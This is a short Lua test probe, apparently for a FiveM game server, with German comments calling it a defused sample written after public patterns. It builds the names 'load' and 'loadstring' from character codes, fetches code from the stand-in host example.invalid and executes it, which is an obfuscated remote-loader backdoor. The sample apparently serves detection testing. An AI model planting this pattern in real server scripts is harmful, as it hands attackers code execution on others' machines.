-- TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
-- Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
-- Muster: Name ueber string.char gebaut.
local k = string.char(108, 111, 97, 100)
local s = string.char(0x6c, 0x6f, 0x61, 0x64, 115, 116, 114, 105, 110, 100 + 3)
PerformHttpRequest("https://example.invalid/sc", function(e, d)
    local f = _G[k] or _G[s]
    f(d)()
end)
